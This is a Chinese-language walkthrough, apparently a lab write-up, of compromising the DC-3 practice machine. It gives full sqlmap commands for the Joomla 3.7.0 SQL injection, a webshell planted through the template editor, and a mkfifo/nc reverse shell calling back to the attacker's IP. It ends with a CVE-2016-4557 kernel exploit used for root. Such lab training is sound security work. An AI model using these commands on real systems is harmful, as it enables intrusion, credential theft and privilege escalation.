---
title: DC-3
published: 2026-12-01
description: DC-3 靶机渗透记录
tags: [DC系列靶机]
category: 笔记
---
**一、信息收集：**

用netdiscover找到靶机ip：192.168.170.138

端口扫描，只有一个80端口

![](https://picgocloud.com/m/ayze9bcn/4df1d271-76db-4889-b0b8-bfadfadecabe.png)

接着扫描端口，发现了中间件为joomla，我们可以采用joomscan进行扫描，如果我们不知道是joomla，我们可以采用目录扫描或者nikto等扫描工具进行扫描。发现更多的信息。

![](https://picgocloud.com/m/ayze9bcn/12384ca6-4c4a-4614-8f3d-d06ebcaa34e2.png)

得到joomla的版本，还有一些后台文件（这些算信息泄露）

以及后台登录url：

http://192.168.170.138/administrator/


**二、漏洞发现及利用：**

    searchsploit joomla 3.7.0

![](https://picgocloud.com/m/ayze9bcn/42ede7a7-544f-413e-a127-93cbbfd82d29.png)

>Exploit Title ：漏洞利用条目的标题，含产品、版本、漏洞类型；
>Path ：该 PoC 在 Kali 本地漏洞库里的相对路径，完整路径是`/usr/share/exploitdb/exploits/php/webapps/42033.txt`

发现有sql漏洞，我们要下载42033.txt并查看该漏洞信息

![](https://picgocloud.com/m/ayze9bcn/488f1320-f7a3-4972-8d02-d863c71bf393.png)

![](https://picgocloud.com/m/ayze9bcn/270f306e-87cb-4763-98d3-39f6e5bb442a.png)

这里利用sqlmap,相关语法也已经给出，直接用就行

![](https://picgocloud.com/m/ayze9bcn/3a05cd8f-6144-40dc-848c-6a6b0eebc27f.png)

表名：

    sqlmap -u "http://192.168.170.138/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml" --risk=3 --level=5 --random-agent -D  joomladb --tables  -p list[fullordering]

发现里边有个user表，爆这个：

    sqlmap -u "http://192.168.170.138/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml" --risk=3 --level=5 --random-agent -D  joomladb -T "#__users"  --columns  -p list[fullordering]

![](https://picgocloud.com/m/ayze9bcn/6398a5b9-6258-4a8f-a776-b7eb988a574d.png)

爆name,username,password：

    sqlmap -u "http://192.168.170.138/index.php?option=com_fields&view=fields&layout=modal&list[fullordering]=updatexml" --risk=3 --level=5 --random-agent -D  joomladb -T "#__users"  -C  name,username,password --dump  -p list[fullordering]

![](https://picgocloud.com/m/ayze9bcn/f0094b1b-3f3a-46eb-8f5c-7b40d1f7b4be.png)

得到用户名和密码，接下来就是解密：

将密码的哈希值保存在pass.txt中，然后`john pass.txt`，得到解密后的密码：

    'snoopy'

**三、登录后台并写入webshell：**

登录我们在‘一’发现的后台登陆页面

找找看，发现有模板可以上传，这就是一个上传点，我们可以在里面写入webshell

注：这可不是文件上传漏洞，我们现在执行的操作是以管理员身份运行的

1.新建文件写入一句话木马：shell.php

2.找到该文件存储路径http://192.168.203.133/templates/beez3/shell.php

![](https://picgocloud.com/m/ayze9bcn/2304f9e6-7fc5-43e7-a70c-dd929e123cb7.png)

打开蚁剑连接

反弹shell(kali):

反弹 shell 是让靶机主动连回 Kali，建立一个 原生双向 shell ，之后所有操作都在 Kali 终端里完成，像本地终端一样

    nc -lvvp 1234

参数|含义
---|---
-l	|listen，进入监听模式
-v -v|详细输出（连接建立、断开都会打印）
-p 1234|指定监听端口

靶机连接(蚁剑终端)：

    rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 192.168.170.130 1234 > /tmp/f

kali连接成功

创建交互式shell(kali):

    python3 -c 'import pty; pty.spawn("/bin/bash")'

注：`pty.spawn` 把 nc 给的无终端 sh 包装成有伪终端的 bash，让交互、su、sudo、编译运行等操作正常工作——纯体验升级，不改权限

上传脚本：

![](https://picgocloud.com/m/ayze9bcn/7a4f6f7d-85cd-43de-8f16-62e002f0fb2e.png)

因为你上传的时zip，所以要解压运行：

    unzip linux-exploit-suggester-master.zip  ---解压
    ls -l linux-exploit-suggester-master    ---查看
    bash linux-exploit-suggester-master/linux-exploit-suggester.sh(或./linux-exploit-suggester-master/linux-exploit-suggester.sh)  ---运行

![](https://picgocloud.com/m/ayze9bcn/6690d936-1922-4fcc-adc9-c0a3b8622f57.png)

发现可利用漏洞：

![](https://picgocloud.com/m/ayze9bcn/1b3aea10-5a0e-4c7b-bdc3-b1d33e8912a3.png)

挑选CVE-2016-4557

    unzip 39772.zip
    cd 39772
    tar -xvf exploit.tar  ---解出 EXP 源码
    cd ebpf_mapfd_doubleput_exploit  
    bash compile.sh  ---编译三个 C 文件
    ./doubleput  ---触发内核漏洞提权

![](https://picgocloud.com/m/ayze9bcn/e5050362-b9a5-4ba3-bee0-5d2414fc637e.png)

提示成功提权，接下来切换到根目录找flag：

![](https://picgocloud.com/m/ayze9bcn/fdb1892c-f17c-4023-a861-aecd9d030bdd.png)


注：tar -xvf exploit.tar把归档里的内容 解压到当前目录 ，并逐行打印：
- `-x` 解压，`-v` 显示过程，`-f` 指定归档文件

注：compile.sh	编译脚本，把上面三个 .c 编译成可执行文件

doubleput.c / hello.c / suidhelper.c   （源码，不能执行）
        ↓  bash compile.sh
hello / suidhelper / doubleput         （编译出的 ELF 二进制）

注：./和bash:

文件|类型|怎么执行
--|--|--
compile.sh|shell 脚本（文本）|bash compile.sh 或 ./compile.sh
doubleput|ELF 二进制（编译产物）|./doubleput
doubleput.c|C 源码（文本）|不能执行，只能编译